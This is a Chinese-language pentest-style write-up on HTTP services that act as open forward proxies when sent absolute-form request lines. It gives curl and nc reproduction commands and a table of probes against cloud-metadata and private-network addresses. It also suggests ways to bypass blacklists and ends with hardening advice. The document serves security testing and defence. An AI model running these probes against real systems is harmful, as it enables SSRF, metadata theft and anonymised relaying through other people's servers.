# HTTP 服务滥用绝对 URI 请求行为开放正向代理

## 一、原理

按 RFC 7230，请求行使用「absolute-form」（`GET http://host/path HTTP/1.1`）时，语义是「让接收方作为代理去取该 URI」，而不是取自己站点上的 `/path`。很多自研网关、反向代理配置错误（或 Squid/代理组件直接暴露在业务端口上）会照做，于是该端口变成了无需认证的公网正向代理。

危害面：
- 隐藏真实来源的跳板（对外发起请求时源 IP 是目标），可绕对端的 IP 封禁/白名单；
- 任意外部站点的取回能力（SSRF 原语），若目标侧黑名单不全则可打内网、读云元数据；
- 定向探测：用该代理判断「目标网络能否访问某地址」，比从本机探测更贴近目标视角。

## 二、前置条件

1. 目标端口可从公网直连（本例 12478/TCP，明文 HTTP）；
2. 无需任何认证 / Cookie / Token；
3. 目标进程具备出网能力（本例可访问公网，且能到达部分外部站点）。

## 三、复现步骤

### 1) 一发定性

```bash
curl -sS -i --noproxy '*' \
  --request-target 'http://example.com/' \
  -H 'Host: example.com' \
  'http://<TARGET_HOST>:<PORT>/'
```

命中回显（节选）：

```http
HTTP/1.1 200 OK
Server: cloudflare
Cf-Cache-Status: HIT
Cf-Ray: <REDACTED>

<!doctype html><html lang=en>...<title>Example Domain</title>...
```

判据：
- 响应体是**被请求的外部站点**的真实页面（不是目标自己的站点/自己站点的 404 页）；
- 响应头里出现上游站点的标识（`Server: cloudflare`、`Cf-Ray`、`Cf-Cache-Status` 等）；
- 目标站点自己的 Server/框架头缺失或被上游头覆盖。

### 2) 原始请求行（等价写法，便于精确控制）

```bash
printf 'GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' \
  | nc -w 8 <TARGET_IP> <PORT>
```

> `curl --request-target` 在部分旧版本/HTTP 版本组合下会把 URI 归一化或不发绝对形式；用 nc 手写请求行可排除客户端干扰。

### 3) 内网 / 云元数据探测与状态码分层

同一手法把请求行换成下列目标，一次性把「能到哪里」摸清：

| 请求行目标 | 实测回显 | 结论 |
|---|---|---|
| `http://169.254.169.254/` | `HTTP/1.1 403`，正文 `msg: 169.254.169.254:80 is ban` | 目标侧**显式黑名单**（代理解析了目标并判定，非静态回显） |
| `http://100.100.100.200/latest/meta-data/` | `HTTP/1.1 502`，`Content-Length: 0` | 转发失败/不可达（阿里云元数据地址未被黑名单挡，但网络路径不通） |
| `http://127.0.0.1:80/`、`http://10.0.0.1/`、`http://192.168.1.1/` | `HTTP/1.1 502` | 连接/转发失败，**不能据此判定端口关闭** |
| `http://localhost/`、`http://172.16.0.1/` | `HTTP/1.1 403`，正文 `msg: connect proxy error`，带 `Proxy-Authenticate: Basic realm=""` | 上游代理风格报错（Squid 系特征），连接失败 |

结论：本例是**纯外网开放代理**（正向代理成立、可当跳板），内网与云元数据方向未打通，属阴性结论——换实现/换端口不值得反复重试，除非发现黑名单可用 URL 编码、重定向、大小写、DNS 重绑定等方式绕过。

## 四、常见失败原因

| 现象 | 原因 |
|---|---|
| 返回的是目标自己的页面/404 | 服务忽略绝对 URI，按 Host 走本地 vhost；换 `--request-target` + nc 手写请求行再确认 |
| 400 Bad Request | 部分代理要求绝对 URI 与 Host 头完全一致；也有实现禁止 absolute-form |
| 连本地代理而不是目标 | 本机有系统代理/代理池，漏了 `--noproxy '*'` |
| 403 `is ban` | 命中目标侧黑名单（元数据/私网），说明有防护；换地址或换编码形式再试 |
| 502 空正文 | 转发链路失败；不代表目标端口关闭 |
| 有条件 200 但内容为空 | 上游需 Host/SNI 或存在连接复用问题，换 `Connection: close` |

## 五、加固建议 / 判死标准

- 服务端应拒绝 absolute-form 请求行（或直接不在此端口暴露代理组件）；
- 若确为业务代理，必须做认证 + 目标白名单 + 禁止 RFC1918/169.254/100.64 段；
- 看到「403 is ban」只说明黑名单存在，不等于安全——黑名单可被编码绕过，需继续测。